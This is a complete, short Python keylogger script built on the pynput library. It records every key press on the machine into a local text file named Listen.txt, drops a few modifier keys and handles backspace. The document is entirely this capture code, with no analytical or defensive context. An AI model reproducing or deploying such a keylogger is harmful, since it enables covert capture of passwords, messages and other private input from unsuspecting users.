from pynput.keyboard import Listener

def writeToFile(key):
    key=str(key)
    key=key.replace("'","")
    if key=='key.shift_r':
        key=''
    if key=='Key.space':
        key=' ' 
    if key=='Key.shift':
        key=''
    if key=='Key.ctrl_l':
        key=''
    if key=='Key.backspace':
        with open('Listen.txt','r+') as f:
            data=f.read()
            f.seek(0)
            f.write(data[:-1])
            f.truncate()
        return
    if key=='\x03':
        key=''
    with open('Listen.txt','a') as f:
        f.write(key)
with Listener(on_press=writeToFile) as l:
    l.join()